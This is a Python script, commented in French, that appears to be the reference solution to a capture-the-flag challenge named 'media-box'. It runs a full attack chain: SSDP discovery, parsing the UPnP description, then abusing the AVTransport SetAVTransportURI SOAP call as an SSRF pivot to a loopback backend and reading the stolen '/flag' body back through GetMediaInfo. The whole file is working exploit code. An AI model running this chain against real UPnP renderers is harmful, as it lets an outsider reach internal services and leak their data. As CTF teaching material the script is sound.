#!/usr/bin/env python3
# Exploit de reference — media-box. 100% stdlib.
#
#   python3 solve/solve.py <host> [renderer_port] [ssdp_port]
#
# Chaine : SSDP (M-SEARCH) -> description XML -> SetAVTransportURI (SSRF vers le
# backend loopback) -> GetMediaInfo (reflet du corps recupere = le flag).
# Ne se connecte JAMAIS directement au backend interne (127.0.0.1:8931).
import re
import sys
import html
import socket
import urllib.request

host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
renderer_port = int(sys.argv[2]) if len(sys.argv) > 2 else 8200
ssdp_port = int(sys.argv[3]) if len(sys.argv) > 3 else 1900


def ssdp_discover():
    msg = (
        "M-SEARCH * HTTP/1.1\r\n"
        "HOST: 239.255.255.250:1900\r\n"
        'MAN: "ssdp:discover"\r\n'
        "MX: 1\r\n"
        "ST: urn:schemas-upnp-org:device:MediaRenderer:1\r\n"
        "\r\n"
    )
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(3)
    try:
        s.sendto(msg.encode(), (host, ssdp_port))
        data, _ = s.recvfrom(2048)
    except socket.timeout:
        return None
    finally:
        s.close()
    m = re.search(r"(?im)^LOCATION:\s*(\S+)\s*$", data.decode("utf-8", "replace"))
    return m.group(1) if m else None


def http_get(url):
    with urllib.request.urlopen(url, timeout=5) as r:
        return r.read().decode("utf-8", "replace")


def soap_call(control_url, action, inner):
    envelope = (
        '<?xml version="1.0"?>\n'
        '<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" '
        's:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">'
        '<s:Body>%s</s:Body></s:Envelope>'
    ) % inner
    req = urllib.request.Request(
        control_url,
        data=envelope.encode(),
        headers={
            "Content-Type": 'text/xml; charset="utf-8"',
            "SOAPACTION": '"urn:schemas-upnp-org:service:AVTransport:1#%s"' % action,
        },
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=8) as r:
        return r.read().decode("utf-8", "replace")


def main():
    # 1) Decouverte SSDP -> LOCATION
    location = ssdp_discover()
    if not location:
        # repli robuste : la description est a un chemin standard
        location = "http://%s:%d/description.xml" % (host, renderer_port)
        print("[!] SSDP muet, repli sur", location)
    else:
        print("[+] SSDP LOCATION:", location)

    # 2) Description XML -> controlURL + backend loopback divulgue
    desc = http_get(location)
    ctrl_m = re.search(r"<controlURL>\s*(.*?)\s*</controlURL>", desc, re.S)
    control_path = ctrl_m.group(1) if ctrl_m else "/AVTransport/control"
    base = re.match(r"(https?://[^/]+)", location).group(1)
    control_url = base + control_path
    print("[+] controlURL:", control_url)

    backend_m = re.search(r"<esp:X_MediaLibraryBackend>\s*(.*?)\s*</esp:X_MediaLibraryBackend>",
                          desc, re.S)
    backend = backend_m.group(1) if backend_m else "http://127.0.0.1:8931/"
    print("[+] backend loopback divulgue:", backend)

    # 3) Enumeration via le pivot (optionnel) : lister l'index du backend
    set_uri = (
        '<u:SetAVTransportURI xmlns:u="urn:schemas-upnp-org:service:AVTransport:1">'
        '<InstanceID>0</InstanceID><CurrentURI>%s</CurrentURI>'
        '<CurrentURIMetaData></CurrentURIMetaData></u:SetAVTransportURI>'
    )
    soap_call(control_url, "SetAVTransportURI", set_uri % html.escape(backend))
    info = soap_call(control_url, "GetMediaInfo",
                     '<u:GetMediaInfo xmlns:u="urn:schemas-upnp-org:service:AVTransport:1">'
                     '<InstanceID>0</InstanceID></u:GetMediaInfo>')
    m = re.search(r"<CurrentURIMetaData>(.*?)</CurrentURIMetaData>", info, re.S)
    index = html.unescape(m.group(1)) if m else ""
    if "/flag" in index:
        print("[+] backend liste /flag via le pivot")

    # 4) SSRF vers le flag : le renderer va chercher /flag en joignant son jeton
    flag_url = backend.rstrip("/") + "/flag"
    soap_call(control_url, "SetAVTransportURI", set_uri % html.escape(flag_url))

    # 5) Reflet : GetMediaInfo.CurrentURIMetaData = corps recupere = le flag
    info = soap_call(control_url, "GetMediaInfo",
                     '<u:GetMediaInfo xmlns:u="urn:schemas-upnp-org:service:AVTransport:1">'
                     '<InstanceID>0</InstanceID></u:GetMediaInfo>')
    m = re.search(r"<CurrentURIMetaData>(.*?)</CurrentURIMetaData>", info, re.S)
    body = html.unescape(m.group(1)) if m else ""

    fm = re.search(r"[A-Za-z0-9_]+\{[^}]*\}", body)
    if fm:
        print("\n[+] FLAG:", fm.group(0))
        sys.exit(0)
    print("\n[-] flag non trouve. reflet:", body[:200])
    sys.exit(1)


if __name__ == "__main__":
    main()
